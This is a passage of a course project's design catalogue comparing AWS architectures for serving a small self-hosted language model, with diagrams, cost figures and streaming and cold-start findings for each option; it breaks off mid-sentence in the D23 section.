# 00 — Design Catalogue

**Every design in one place, with diagrams.** Supersedes the scattered A-G / Hybrid 1-4 / P1-P6
naming across the old files. **One scheme: D1–D25.**

> Diagrams are Mermaid — they render in VS Code, GitHub and Obsidian, **not** in a terminal.
> Costs are per 30-minute demo unless marked *production*; full model in `02_cost-model.md`.

> ### Where this file stands — 2026-12-09, after two reviewer passes
>
> **🔭 Mode: exploration, not selection.** Requirements are not confirmed by the professor or TA
> yet. **Nothing here is being narrowed down.** The job is to have every viable design worked out
> and costed *before* the requirements land, so that the moment they do, building starts the same
> day. Designs are added, never deleted — a rejected design with a sourced reason is a slide.
>
> **Settled and not worth re-reading:** the engine (llama.cpp, by elimination of nine);
> Fargate has no GPU; **Lambda GPU cannot stream**; llama-server queues unboundedly and releases
> slots on abort; **ECS cold start is ~45–85 s, once, at deploy, and no user or load test ever
> sees it** (`research/cold-start-fargate.md`).
>
> **Corrected in place — the ❌ boxes are deliberate.** They stay because the correction is
> usually a better slide than the original claim was. The big ones: aggregate throughput is *not*
> fixed on CPU; Qwen3.5-2B is a *hybrid* whose KV arithmetic is nothing like a dense 2B;
> sustainable arrival rate is **~0.07–0.15 req/s**, not the ~2 this folder used to say; the
> weights are **not** the dominant cold-start term.
>
> ### ⚠️ A constraint changed on 2026-12-09 — read this before trusting any ranking below
>
> *"The class stack means the things we have learned in this course, not that exact stack."*
>
> Every ranking in this file was written assuming near-literal resemblance to the course's
> reference stack, which is what made **D13 (ECS on EC2)** score as "high grading risk" and kept
> the whole GPU family out of contention. **That weighting is wrong and is being redone.**
> Treat every ⭐ and every "grading risk" note below as provisional until the tracks in
> **Part 8** close.
>
> ### ✅ All four Part 8 tracks landed later on 2026-12-09
>
> **D26 (fractional GPU) closed — against.** A 1/8 L4 gets full bandwidth *while scheduled*, but
> AWS does not publish the scheduler (**8× spread**) and CUDA profiling is disabled on vGPU.
> ⚠️ **Its cost table was also wrong by 25%** — it compared against the x86 Fargate rate while our
> design is ARM64. Corrected in place.
>
> **The bigger-model question is answered, and the answer is not a GPU.** It is **MoE + RAM**:
> **+2.8¢/demo** buys 24 GiB and a 35B-total/3B-active model at ~8.6 tok/s. `research/model-survey.md`.
>
> **D27 and D28 are fully costed with our own measurements** — the 491-token tool tax, the
> 1,013-tokens-per-PDF-page figure, and the **`-b 256`** finding that is the single
> highest-value one-line change in the project.
>
> **Still undecided — seven items, listed in `05_what-to-build.md` §3e.** Chief among them:
> `--parallel` 2 or 4, and whether **D23** survives or is replaced by **X9**
> (`11_combinations.md` §5). **Read §3e after this file, not before.**

---

## How to read this

Most of these are not rival whole-system designs — they are **choices on five independent axes**.
A complete design picks one from each.

> **Axis 5 is not optional.** The UI is a required deliverable, and a chat UI makes hard demands
> of the backend — streaming that nothing buffers, aborts that free slots, a store to regenerate
> from. **Each design below carries a `UI:` line saying what it can and cannot support.**
> Full reasoning in `09_the-ui.md`.

```mermaid
flowchart TD
    subgraph AX["The five axes"]
        A1["<b>1. Serving</b><br/>CPU llama.cpp · GPU vLLM<br/>serverless GPU · managed"]
        A2["<b>2. Topology</b><br/>monolith · two-tier<br/>event-driven · serverless"]
        A3["<b>3. Edge and gate</b><br/>bare ALB · CloudFront<br/>API Gateway + Cognito · WAF"]
        A4["<b>4. Data and cache</b><br/>none · exact cache<br/>semantic cache · conversation store"]
        A5["<b>5. UI</b> <i>(compulsory)</i><br/>llama-server's own page · Open WebUI<br/>our SPA from S3+CloudFront · our SPA from the gateway"]
    end
    AX --> C["A complete design = one choice per axis"]
    style C fill:#1e3a5f,color:#fff
```

---

# Part 1 — The simple ones

## D1 · Monolith, CPU

```mermaid
flowchart LR
    CL["Artillery / client"] --> ALB["public ALB :80"]
    ALB --> T["Fargate task<br/>FastAPI :8000<br/>↓ localhost<br/>llama-server :8080"]
    T --> S3[("S3<br/>model GGUF")]
    style T fill:#2d4a22,color:#fff
```

**$0.132** · cheapest, fastest hop, worst isolation. A gateway fix costs a 4-minute model reload.
Good "we considered it" slide.

**UI:** serves one fine, but a **bad** one — no store means no history, no sidebar, no regenerate. Chat that forgets everything on reload.
## D2 · Two-tier, CPU — **the class stack**

```mermaid
flowchart LR
    CL["Artillery / client"] --> ALB["public ALB :80"]
    ALB --> GW["Gateway · Fargate<br/>FastAPI :8000"]
    GW --> IALB["internal ALB :8080"]
    IALB --> INF["Inference · Fargate 4 vCPU<br/>llama-server, N slots"]
    MF["ModelFetcher<br/>init container"] -.->|"S3 → /models"| INF
    S3[("S3 model bucket<br/>outside the stack")] --> MF
    style INF fill:#2d4a22,color:#fff
    style GW fill:#1e3a5f,color:#fff
```

**$0.156** · the given baseline. `stack.py` is graded against this shape. Gateway ships a
**no-op rate limiter** and **no admission control** — those gaps are the assignment.

**UI:** same ceiling as D1. Streaming works; everything that needs memory does not.
## D3 · Two-tier + admission layer + cache + event tail ← ⭐ **THE SYSTEM** (with D23)

```mermaid
flowchart LR
    CL["Artillery / client"] --> WAF["WAF<br/>rate-based rule, per IP"]
    WAF --> ALB["public ALB"]
    ALB --> GW["<b>Gateway</b><br/>① token bucket, per user<br/>② admission control, bounded<br/>③ output budget<br/>④ safety filter"]
    GW --> R[("Redis / Valkey<br/>exact cache + limiter state")]
    R -->|hit, 0 slots| GW
    GW -->|miss| IALB["internal ALB"]
    IALB --> INF["Inference · Graviton<br/>llama-server"]
    GW -.->|"fire and forget"| EB["EventBridge / SQS"]
    EB --> L1["metering"]
    EB --> L2["audit ledger"]
    EB --> L3["analytics"]
    style GW fill:#1e3a5f,color:#fff
    style INF fill:#2d4a22,color:#fff
    style R fill:#4a3728,color:#fff
```

**$0.138 on Graviton** — *cheaper than D2* despite adding three features, because Graviton's 20%
pays for them. **Lowest risk per unit of capability.**

---

**UI:** **the first design where the good UI is buildable.** The queue gives real *"#4 in line, ~12 s"*; the Redis doubles as the **resumable-stream buffer** so a reload keeps the answer; the cache gives a **cached** badge; `/metrics` gives a live **slot meter**. Serve the SPA as static files from the gateway — one origin, no CORS, no CDN in the stream path.

# Part 2 — The gate and edge variants

## D4 · Gated — API Gateway + Cognito

```mermaid
flowchart LR
    CL["client"] --> APIG["<b>API Gateway REST</b><br/>Cognito JWT authorizer<br/>usage plans + API keys<br/>per-request throttling"]
    APIG -->|VPC Link| GW["Gateway<br/>token bucket + admission"]
    GW --> R[("Redis")]
    GW --> INF["Inference"]
    style APIG fill:#5a2d5a,color:#fff
    style GW fill:#1e3a5f,color:#fff
```

**Fixes the spoofable `user_id`** — identity comes from a validated JWT, not the request body.

> ### ✅ Streaming question resolved from AWS docs
> **HTTP API (v2) cannot stream at all** — *"Response streaming is only supported for REST APIs"*,
> 30 s integration timeout, **not adjustable**. Dead end.
> **REST API with `responseTransferMode: STREAM` does stream** — `HTTP_PROXY`/`AWS_PROXY` only,
> **15 min total / 5 min idle (Regional)**, and only **30 s idle on edge-optimized**. The 29 s
> figure everyone quotes applies to `BUFFERED` only.
> ⚠ It is incompatible with endpoint caching, content encoding and VTL transforms — and **AWS's
> own page says 15 minutes in one paragraph and 5 minutes two paragraphs later.** Present that as
> a documentation inconsistency rather than picking a number.
> Details: `research/ingress-and-streaming.md` §3.

**UI:** best auth story — Cognito Hosted UI means no password handling of our own. The cost is an
extra hop the reference stack does not have, at $3.50/M requests.
## D5 · Edge — CloudFront in front

```mermaid
flowchart LR
    CL["client"] --> CF["<b>CloudFront</b><br/>CloudFront Function: reject junk<br/>Lambda@Edge: per-key limit"]
    CF --> ALB["public ALB"]
    ALB --> GW["Gateway"]
    GW --> INF["Inference"]
    style CF fill:#5a2d5a,color:#fff
```

Rejects garbage before it costs VPC money, and CloudFront **does stream**: AWS states it
*"returns the object to the client as the object is received at the edge location"* for
`Transfer-Encoding: chunked`.

> ### ❌ Correction — the compression hazard I kept repeating is not real
> This folder said SSE must be excluded from CloudFront compression. **There is nothing to
> exclude.** `text/event-stream` **is not in CloudFront's list of compressible Content-Types**,
> and compression additionally requires a `Content-Length` header that chunked SSE does not have.
> Excluded twice over. **The real compression risk is our own origin** — FastAPI's
> `GZipMiddleware` will buffer the whole stream before CloudFront ever sees it.

> ### ⚠ The two hazards that *are* real, and neither was in this folder
> **(a) Origin response timeout: 30 s default, 1–120 s — and it is also an *inter-packet*
> timeout.** CPU-only TTFB can exceed it. Worse, on GET/HEAD CloudFront **retries up to 3 times**
> — a retried generation is 3x the cost and a duplicated answer.
> **(b) Request collapsing.** Simultaneous requests for the same object get **one** origin
> response fanned out to all of them. **Two users asking the same question concurrently share one
> generation** — which sounds like a free cache and is actually a correctness bug. Fix with the
> managed `CachingDisabled` policy, or POST.

---

**UI:** fastest static delivery, **and the biggest risk to the one thing the UI cannot live without.** ❌ *Not for the reason stated here before: `text/event-stream` is **not** in CloudFront's compressible-types list, so there is nothing to exclude (see the correction box in D5 above).* The real traps are the **30 s origin response timeout — which is also an inter-packet timeout** — and **request collapsing**. Verify the stream end to end through the distribution.

# Part 3 — The rejected ones (worth a slide each)

## D6 · Event-driven, async

```mermaid
flowchart LR
    CL["client"] --> ALB["ALB"]
    ALB --> GW["Gateway<br/>returns job id immediately"]
    GW --> Q["SQS"]
    Q --> W["Inference workers"]
    W --> ST[("result store")]
    CL -.->|"poll / WebSocket"| ST
    style Q fill:#6b2020,color:#fff
```

**Best backpressure story in the catalogue — and it fails the test.** Artillery measures a
synchronous HTTP response; here it would measure enqueue latency, which is meaningless.
**The queue belongs behind a held-open connection, not in front of the client.**

**UI:** **breaks it.** Fire-and-poll gives no token stream, so the user watches a spinner and then gets a wall of text. Everything in §3 of `09_the-ui.md` — TTFT, reading speed, the peak-end effect — says this is the worst possible choice for chat.
## D7 · Serverless CPU — Lambda

```mermaid
flowchart LR
    CL["client"] --> FU["Function URL / ALB"]
    FU --> LM["Lambda, 10 GB<br/>model in /tmp or EFS<br/>SnapStart, response streaming"]
    style LM fill:#6b2020,color:#fff
```

**You pay the model load on every cold start.** Sub-500 ms claims exist but are single-author blog
reports. **Right for the control plane** — auth, metering, async consumers — **wrong for inference.**

**UI:** streaming from Lambda works via response streaming, but **cold start lands on TTFT**, the most latency-sensitive number there is. See `10_cold-start.md` §4.
## D8 · Dataflow — Kinesis

```mermaid
flowchart LR
  C[Client] --> P[Producer]
  P --> K["Kinesis stream<br/>N shards"]
  K --> W["Consumer<br/>llama-server"]
  W --> S[(Results)]
  C -. poll .-> S
  K -. "head-of-line block<br/>per shard" .-> K
```

Wrong shape. Chat is request/response, not an ordered record stream, and **a shard blocks where a
queue would not** (note 21). One line in the slides.

**UI:** breaks it, same as D6, plus per-shard head-of-line blocking that a user would feel as random stalls.
## D9 · Fully managed — Bedrock / SageMaker

```mermaid
flowchart LR
  C[Client] --> G["FastAPI gateway"]
  G --> B["Bedrock /<br/>SageMaker endpoint"]
  B --> M(["Model<br/>AWS-operated"])
  X["slots, ctx-size,<br/>batching"]:::gone -.->|not ours to tune| B
  classDef gone stroke-dasharray: 4 3
```

No infra, elastic, per-token cost — and **zero control over slots**, which is the entire subject of
this course. SageMaker Serverless caps ~6 GB with no GPU; real-time endpoints bill continuously.
**The road not taken, as one slide.**

---

**UI:** streams fine and needs no work — **and there is no slot meter, no queue position, no token budget to show**, because none of it is ours. The UI would have nothing of our design to display.

# Part 4 — The production designs

## D10 · GPU + vLLM — **the production default**

```mermaid
flowchart LR
    CL["client"] --> ALB["ALB"]
    ALB --> GW["Gateway"]
    GW --> V["<b>vLLM</b> · g6.xlarge L4<br/>continuous batching<br/>PagedAttention<br/>~2000 tok/s"]
    style V fill:#2d4a22,color:#fff
```

**$0.11 per 1M output tokens vs CPU's $4.90 — 44x cheaper per token**, despite costing 4x more per
hour. Correct above **~45 tok/s sustained**. ⚠ **Fargate has no GPU**, so this is ECS-on-EC2 or
EKS — the largest possible deviation from the graded `stack.py`.

**UI:** at ~2,000 tok/s, generation is **400x reading speed** — so the UI must *deliberately* not be the bottleneck: no per-token re-render, batch frames. **Speed stops being a UX feature well before this point** (§3 of `09_the-ui.md`); past ~5 tok/s the user cannot tell.
## D11 · Serverless GPU — scale to zero

```mermaid
flowchart LR
    CL["client"] --> EP["Modal / RunPod / Beam<br/>cold start ~2-4 s<br/>memory snapshotting<br/><b>zero cost at idle</b>"]
    style EP fill:#2d4a22,color:#fff
```

**A 2-4 second GPU cold start makes scale-to-zero viable for interactive chat**, not just batch.
No AWS option is close — SageMaker async wakes in *minutes*. ⚠ **Off AWS**, so it conflicts with a
CDK-graded assignment. A production answer and a presentation answer, not a submission answer.

**UI:** the cold start is visible **as TTFT on the first message**, which is exactly where users judge the product. Reported 1.8-4.2 s is survivable with an honest typing indicator; a keep-warm floor removes it and reinstates idle cost.
## D12 · Tiered multi-model with overflow ← *a slide, not the system*

```mermaid
flowchart TD
    CL["client"] --> GW["<b>Gateway</b><br/>authn · token bucket · admission"]
    GW --> EC[("exact cache")]
    EC -->|hit| GW
    GW -->|miss| RT{"<b>Router</b><br/>Strategy: tier,<br/>prompt length, load"}
    RT -->|"free tier, short"| SM["small model<br/>CPU pool"]
    RT -->|"paid tier, long"| LG["large model<br/>GPU pool"]
    RT -->|"both saturated"| API["hosted API<br/><b>overflow / failover</b>"]
    GW --> PG[("Postgres<br/>conversation tree")]
    GW -.-> EB["event tail:<br/>metering · audit · analytics"]
    style RT fill:#5a2d5a,color:#fff
    style GW fill:#1e3a5f,color:#fff
    style API fill:#4a3728,color:#fff
```

**The strongest product design, and it is one mechanism doing three jobs:** "let users pick a
model" becomes a feature, model choice becomes a **Strategy**, and **overflow to a hosted API is
the real answer to running out of capacity** — which is LiteLLM's documented production pattern.

**UI:** **the only design where the model picker is real rather than cosmetic**, and the overflow path lets the UI say *"busy — answering on the backup model"* instead of failing. The richest product surface of the twelve.

---

# Part 5 — The two from the class sweep that are not variants of the above

## D13 · ECS on EC2 instead of Fargate

```mermaid
flowchart LR
  C[Client] --> ALB[ALB]
  ALB --> S["ECS service"]
  S --> N1["EC2 instance<br/>c7g / g6<br/><b>we manage it</b>"]
  N1 --> GW["gateway<br/>container"]
  N1 --> LS["llama-server<br/>container"]
  CP["capacity provider<br/>ASG · AMI · drivers"] -.-> N1
  style N1 fill:#4a3728,color:#fff
```

**For:** cheaper than Fargate when sustained, Reserved and Spot available, and **the only route to
a GPU on AWS** (g5/g6) — see the box under D10.
**Against:** we manage instances, AMIs and drivers; `stack.py` stops resembling the class stack;
and for a 30-minute demo the saving is **pennies**.

> **Reject for the submission — but this is the honest answer to "how would you scale this for
> real?", and that question will be asked.** Have it ready.

**UI:** no difference. The platform is invisible above the ALB.

---

## D14 · Semantic layer — OpenSearch (Week 9)

```mermaid
flowchart LR
  C[Client] --> GW["gateway"]
  GW --> EM["embed prompt"]
  EM --> OS[("OpenSearch<br/>k-NN")]
  OS -->|"similarity > threshold"| HIT["return stored answer<br/><b>semantic cache</b>"]
  OS -->|"miss"| LS["llama-server"]
  OS -.->|"RAG: retrieve docs<br/><b>lengthens the prompt</b>"| RAG["bigger prefill<br/>more ctx per slot"]
  style HIT fill:#2d4a22,color:#fff
  style RAG fill:#5a1e1e,color:#fff
```

**Two different things, routinely confused:**

1. **Semantic cache** — embed the prompt, k-NN for a near-duplicate above a threshold, return the
   stored answer. Catches paraphrases that an exact-match cache misses. **Credible bonus**, but it
   puts an embedding model on the critical path.
2. **RAG** — retrieve documents and stuff them into the prompt.

> **RAG is a trap for this brief.** It **lengthens the prompt**, which raises prefill cost and eats
> the per-slot `--ctx-size` budget. **It makes the system slower to buy accuracy we are explicitly
> not graded on.** Name it as deliberately rejected — that reads as judgement, not as a gap.

**UI:** the semantic cache needs a visible **"similar question"** affordance or users will think
the model ignored them. That honesty requirement is part of its cost.

---

# Part 6 — The serverless space, properly

I had collapsed "serverless" into three one-line rejects (D7, D9, D11). That was lazy: **AWS has
at least seven distinct serverless-ish substrates for this workload, and one of them changed three
weeks ago.**

## The substrate matrix — read this before the designs

| Substrate | GPU? | Scale to zero? | HTTP + token streaming? | Our verdict |
|---|---|---|---|---|
| **ECS Fargate** | ❌ **no GPU** | no — min 1 task | ✅ | **the class stack** |
| ECS on EC2 | ✅ | via ASG, manual | ✅ | **D13** |
| EKS + Karpenter | ✅ | ✅ | ✅ | **D20** — heaviest possible deviation |
| **Lambda Managed Instances + GPU** | ✅ **new, 18 Nov 2026** | ✅ (opt in) | ❌ **settled — Event Functions only, no streaming** | **D15 — the big new option, now disqualified for chat** |
| Lambda, standard, CPU | ❌ | ✅ | ✅ response streaming | **D7** |
| SageMaker Serverless | ❌ **no GPU**, ~6 GB cap | docs say **N/A** | ✅ | **D16** — ruled out by the GPU gap |
| SageMaker Async | ✅ | ✅ `MinCapacity=0` | ❌ **S3 in, S3 out** | **D17** — wrong shape |
| SageMaker Real-time + inference components | ✅ | ⚠ reported, one source | ✅ | **D18** |
| **Bedrock Custom Model Import** | ✅ (managed) | ✅ after **5 min idle** | ✅ | **D19 — our weights, no infra** |
| App Runner | ❌ | ✅ | ✅ | no GPU — same dead end as Fargate |
| AWS Batch | ✅ | ✅ | ❌ batch only | wrong shape |
| Modal / RunPod / Beam | ✅ | ✅ | ✅ | **D11** — off AWS |

> ### The finding that reorganises this whole section
> **"Serverless" is three independent properties, and AWS never gives you all three at once:**
> **scale to zero · a GPU · a streaming HTTP response.**
>
> | | zero | GPU | stream |
> |---|---|---|---|
> | Fargate | ❌ | ❌ | ✅ |
> | Lambda CPU | ✅ | ❌ | ✅ |
> | **Lambda GPU** | ✅ | ✅ | **❌ settled — see below** |
> | SageMaker Async | ✅ | ✅ | ❌ |
> | SageMaker Real-time + IC | ⚠ | ✅ | ✅ |
> | Bedrock CMI | ✅ | ✅ | ✅ *(but a ~1 min cold start)* |
>
> **That table is a slide on its own.** Every rejection below is one of these three boxes being
> empty, and it reframes "why didn't you go serverless?" from a cost answer into an architecture
> answer.

---

## D15 · Lambda Managed Instances + GPU — **announced 18 November 2026**

```mermaid
flowchart LR
  C[Client] --> FN["Lambda <b>Event Function</b>"]
  FN --> EE["execution environment<br/>1 GPU each"]
  EE --> V["vLLM / SGLang<br/><i>AWS base image</i>"]
  V --> G(["<b>g6f fractional L4</b><br/>3 / 6 / 12 GB"])
  CP["capacity provider<br/>AllowedInstanceTypes"] -.-> EE
  Z["scale to zero<br/><i>opt in</i>"] -.-> EE
  X["<b>Web Functions?</b><br/>not documented"]:::warn -.-> FN
  classDef warn fill:#5a1e1e,color:#fff
  style G fill:#2d4a22,color:#fff
```

**Verified against the AWS announcement and the developer guide**, not blogs:

| | |
|---|---|
| instances | G4dn (T4 16 GB), G5 (A10G 24), G6 / Gr6 (L4 24), **G6e (L40S 48)**, **G6f / Gr6f fractional L4 — 3, 6 or 12 GB** |
| base images | **vLLM, SGLang and PyTorch preinstalled**; `-soci` tags ship a prebuilt SOCI index |
| packaging | **container image only**, up to 32 GB |
| memory | MemorySize 2–32 GB · **AcceleratorMemorySize 3–48 GB** |
| concurrency | **`PerExecutionEnvironmentMaxConcurrency`, default 4, max 48** · 1 GPU per environment |
| scale to zero | supported, opt in. **Default `MinExecutionEnvironments` = 1** |
| pricing | **EC2 on-demand + 9.75% Lambda management fee + $0.20 / M requests** |
| cold start | SOCI lazy loading and streaming artifacts from S3. **No figures published** |

> ### Three things here are remarkable for this project
>
> **1. `PerExecutionEnvironmentMaxConcurrency` default 4, max 48 — that is the slot model, managed.**
> The exact parameter the whole capstone is about, exposed as a Lambda setting. Our `--parallel N`
> argument transfers wholesale.
>
> **2. `g6f` fractional L4 at 3 GB breaks the granularity argument.** `03_the-unit-argument.md`
> says *"you cannot buy a tenth of a GPU."* **As of three weeks ago, on AWS, you can.** Our 1.3 GB
> Q4 model fits a 3 GB slice. That is not a footnote — it is the argument being overturned by a
> release mid-project, and saying so out loud is a better slide than the original claim.
>
> **3. AWS ships vLLM and SGLang base images**, which removes most of the reason vLLM looked risky.

> ### ❌ SETTLED 2026-12-09 — and it disqualifies D15 for a chat UI
>
> **Lambda GPU cannot stream tokens.** AWS's own page, verbatim: *"Lambda Managed Instances
> currently support only Lambda Event Functions."* There is no Web Function shape on the GPU path,
> so every response returns whole. **A sub-second TTFT target is not merely hard here — TTFT is not
> an observable quantity through a Lambda invoke at all.**
>
> **Cold start is also now measured, and it is minutes, not seconds** (two independent day-one
> reports): first publish to `Active` **484 s**; Lambda init phase **156,397 ms**, of which
> `torch.compile` **43.5 s** and engine init **64.9 s**; scale-from-zero on a separate test
> **~260 s**, dominated by image pull/unpack (143.5 s), not weight download (44.3 s). AWS's own
> warning: *"scaling from zero can take several minutes."*
>
> **One more gotcha before anyone tries it:** AWS's own 1.5B walkthrough needs `MemorySize` 16,384
> MB, which at the default 2 GiB/vCPU asks for 8 vCPUs — **every vCPU on a g6.2xlarge** — and fails
> to activate with `IncompatibleAcceleratorInstanceTypes`. AWS never suggests a `g6.xlarge`
> anywhere; its examples use `g6.4xlarge`. **Budget g6.2xlarge minimum.**
>
> **D15 keeps its place in the deck as the strongest "we checked the newest thing AWS shipped and
> it does not fit" slide.** That is worth more than a design we could not have built anyway.

**Two blockers, and the second is a deadline risk:**

- ⚠ **Documented for Event Functions only.** The announcement and the guide never mention Web
  Functions or response streaming — **they do not say it is unsupported, they say nothing at all.**
  Event Functions invoke sync, async or via ESM. **Whether a GPU function can stream tokens over
  HTTP is **settled — it cannot** (see the ❌ box under D15), and chat without streaming is D6
  (`09_the-ui.md` §1).
- ⚠ **The EC2 quota `Running On-Demand G and VT instances` defaults to 0 vCPUs.** A quota increase
  is needed *before* anything deploys. **Request it now if we want this path** — quota approvals
  are not instant and the deadline is 17 December.

**UI:** full, *if* streaming works. Unknown until tested — see the test in §"What to do".

---

## D16 · SageMaker Serverless Inference

```mermaid
flowchart LR
  C[Client] --> EP["SageMaker Serverless<br/>endpoint"]
  EP --> M["model, <b>CPU only</b><br/>~6 GB cap"]
  X["no GPU"]:::warn -.-> M
  classDef warn fill:#5a1e1e,color:#fff
```

Scales to zero (blogs say so; **the official AWS feature matrix marks scale-to-zero `N/A`** for
serverless — the sources conflict), cold start reported 1–5 s. **No GPU, ~6 GB model cap.**

> **Reject.** It is Lambda-with-more-steps for our purposes: the same CPU-only constraint we
> already have on Fargate, minus the control.

**UI:** streams, but nothing of ours to show. Same as D9.

---

## D17 · SageMaker Asynchronous Inference

```mermaid
flowchart LR
  C[Client] --> EP["async endpoint"]
  EP --> SQ["internal queue"]
  SQ --> W["GPU worker"]
  W --> S3[("S3 output")]
  C -. "poll / SNS" .-> S3
  AS["autoscale on queue depth<br/><b>MinCapacity = 0</b>"] -.-> W
  style S3 fill:#5a1e1e,color:#fff
```

**The only AWS-native option that genuinely scales a GPU to zero on queue depth** — and the I/O is
**S3 in, S3 out**. There is no token stream to give the UI.

> **Reject, and it is D6's rejection in managed clothing.** Worth one line precisely because it
> *looks* like the answer: GPU ✅, scale to zero ✅, streaming ❌. **Two out of three.**

**UI:** breaks it.

---

## D18 · SageMaker Real-time + inference components

```mermaid
flowchart LR
  C[Client] --> EP["real-time endpoint"]
  EP --> IC1["inference component<br/>model copy 1"]
  EP --> IC2["copy 2 … n"]
  IC1 --> GPU(["shared GPU"])
  IC2 --> GPU
  Z["copies scale to 0<br/><i>one source only</i>"]:::warn -.-> IC2
  classDef warn fill:#4a3728,color:#fff
```

Real-time endpoints stream and support GPUs; **inference components pack several model copies onto
one endpoint, and a copy can reportedly scale to zero.** That is the closest AWS gets to all three
properties at once.

> ⚠ **One blog is the only source for component scale-to-zero. Verify in the AWS docs before this
> goes on a slide.** And the endpoint itself still bills while any component is up.

**Reject for us:** it is a different deployment model from `stack.py`, which is graded on
commonalities with the class stack.

**UI:** full. Nothing of our slot design to show.

---

## D19 · Bedrock Custom Model Import — **our own weights, zero infrastructure**

```mermaid
flowchart LR
  S3[("S3<br/>our Qwen weights")] --> IMP["Custom Model Import<br/><i>free</i>"]
  IMP --> BR["Bedrock managed<br/>custom model"]
  C[Client] --> GW["our gateway"]
  GW --> BR
  BR -.->|"idle 5 min"| Z["scale to zero"]
  Z -.->|"next call"| CS["cold start<br/><b>up to ~1 min</b>"]
  style Z fill:#2d4a22,color:#fff
  style CS fill:#5a1e1e,color:#fff
```

The genuinely interesting managed option, and **not the same as D9**: this serves **our** model,
not a frontier model.

| | |
|---|---|
| import | **free** |
| inference | per **Custom Model Unit-minute**, in 5-minute windows, from first invocation |
| rates | sources conflict — **$0.05718** and **$0.1433** per CMU-minute both quoted. **Check the AWS pricing page** |
| storage | ~$1.95 per unit per month |
| idle | **scales to zero after 5 minutes of no invocations** |
| cold start | **up to ~1 minute** |
| Qwen | AWS publishes a Qwen deployment guide for it |
| **GGUF** | ⚠ **unconfirmed.** CMI documents specific architectures; nothing I found says GGUF is accepted. **Probably means re-exporting from safetensors** |

> **Reject as the main system — a ~1 minute cold start is fatal for interactive chat**, and
> 5-minute idle windows make the demo gap a liability rather than a saving.
>
> **But keep it as the overflow target** (D21). On the overflow path a cold start costs nothing,
> because overflow only fires when the local pool is already saturated and the alternative is a
> 429.

**UI:** full, and the first message after idle is a minute long. Needs an honest indicator.

---

## D20 · EKS + Karpenter, GPU nodes scaling to zero

```mermaid
flowchart LR
  C[Client] --> ING["ALB ingress"]
  ING --> POD["vLLM pods"]
  KEDA["KEDA<br/>scale on queue depth"] --> POD
  KARP["Karpenter<br/>provision / deprovision<br/>GPU nodes"] -.-> N["g6 spot nodes"]
  POD --> N
  style N fill:#4a3728,color:#fff
```

The most capable option on the list and **the largest possible deviation from the graded
`stack.py`**. KEDA on queue depth plus Karpenter for GPU nodes is a documented community pattern
(an AWS sample does exactly this for hybrid burst, scaling **only the baseline deployment** so the
burst tier cannot drive a feedback loop).

> **Reject on scope, not on merit** — and say so: *"EKS is the right answer at 100x our load, and
> it is the wrong answer for a system graded on resembling a 200-line CDK stack."*

**UI:** no difference.

---

# Part 7 — The hybrids

**The constraint that shapes all of them:** `01_the-brief.md` requires a **local SLM we serve
ourselves**. So every hybrid below keeps our own llama.cpp pool as the **primary** path. A hybrid
where the hosted model answers most requests is not this assignment.

```mermaid
flowchart TD
  R{"Router<br/><i>Strategy</i>"} -->|"normal"| L["<b>local pool</b><br/>Fargate CPU · llama.cpp"]
  R -->|"local saturated"| O["overflow tier"]
  R -->|"everything saturated"| E["<b>429 + Retry-After</b><br/><i>the honest floor</i>"]
  O --> O1["D21 · Bedrock"]
  O --> O2["D22 · GPU burst"]
  O --> O3["D23 · smaller local model"]
  style L fill:#1e3a5f,color:#fff
  style E fill:#2d4a22,color:#fff
```

> **Every hybrid is the same mechanism — a Strategy at the router — with a different second tier.**
> That is why they belong together, and why building one means the others are a config change.

---

## D21 · Local baseline + **Bedrock overflow**

```mermaid
flowchart LR
  C[Client] --> GW["gateway<br/>admission + cache"]
  GW -->|"slot free"| LS["llama-server<br/>4 slots · Fargate"]
  GW -->|"queue over threshold"| BR["Bedrock<br/><i>on-demand, per token</i>"]
  GW -->|"both over budget"| R429["429 + Retry-After"]
  BR -.-> CAP["<b>hard spend cap</b>"]
  style BR fill:#4a3728,color:#fff
  style CAP fill:#5a1e1e,color:#fff
```

**For:** the overflow tier has **zero idle cost** — per-token, nothing running. It is LiteLLM's
documented production fallback pattern. Under Artillery saturation the system **degrades instead
of refusing**, which is a far better live demo than a wall of 429s.

**Against, and this needs a decision:**

> ⚠ **Serving a frontier model on overflow could read as "not serving your own model."** The brief
> is a local SLM. Mitigations: cap overflow at a small share, label it in the UI, and **report
> local vs overflow separately in `/metrics`** so nothing is hidden. **Worth asking the TA**, and
> the question is already in the list at the end of this file.

Also: Bedrock model access must be enabled in the account, and a **hard spend cap matters** —
an Artillery run against an uncapped per-token overflow is a real bill.

**UI:** *"busy — answered on the backup model"* badge. Honest and visibly a feature.

---

## D22 · CPU baseline + **GPU burst**

```mermaid
flowchart LR
  GW["gateway"] -->|"baseline"| F["Fargate CPU<br/>always warm"]
  GW -->|"burst"| G["GPU tier<br/>ECS on EC2 · or Lambda GPU"]
  K["scale on <b>queue depth</b><br/>not CPU"] -.-> G
  N["scale the <b>baseline only</b><br/><i>burst tier must not<br/>drive the signal</i>"]:::note -.-> K
  classDef note fill:#4a3728,color:#fff
  style G fill:#5a2d5a,color:#fff
```

The AWS EKS hybrid-burst sample does exactly this shape, and its non-obvious lesson is worth
stealing: **scale on the baseline deployment only**, because the burst tier has worse baseline
performance and scaling on it creates a feedback loop.

**Against:** GPU burst has a cold start measured in minutes on ECS/EC2 — by the time it is up, the
Artillery run is over. **Burst only helps for sustained load, which is exactly what a 15-minute
graded test is not.**

> **Reject for the demo, keep as the "how would you scale this" answer.** Pair it with the
> break-even from `02_cost-model.md` §4: **~45 sustained output tokens/sec** is where the GPU
> starts winning.

**UI:** no difference; the tier is invisible above the gateway.

---

## D23 · Two models on one task — **the fast lane**

```mermaid
flowchart LR
  C[Client] --> GW["gateway"]
  GW --> RT{"Strategy:<br/>tier · prompt length ·<br/>queue depth"}
  RT -->|"short / free tier / busy"| S["<b>~1B</b> · 2 slots<br/>~20 tok/s"]
  RT -->|"long / paid tier / idle"| Q["<b>2B</b> · 2 slots<br/>~11 tok/s"]
  style S fill:#2d4a22,color:#fff
  style Q fill:#1e3a5f,color:#fff
```

**No new AWS service, no new task, no new bill** — two `llama-server` processes (or one with two
models) inside the existing inference task, and a Strategy in the gateway.

**Why this is the strongest hybrid for *this* brief:**

- it is **entirely our own infrastructure** — no "are you really serving your own model?" question
- the model picker in the UI becomes real, which is the single most recognisable chat-product feature
- under load the router can **downshift to the 1B to keep users above reading speed** (~5 tok/s,
  `09_the-ui.md` §3) instead of letting everyone crawl at ~4.8 tok/s *(corrected from 2.8)*
- **cost: the extra RAM for a second model**, and that is all

> **This is the hybrid to build.** It gets the Strategy pattern, the tiering story and the graceful
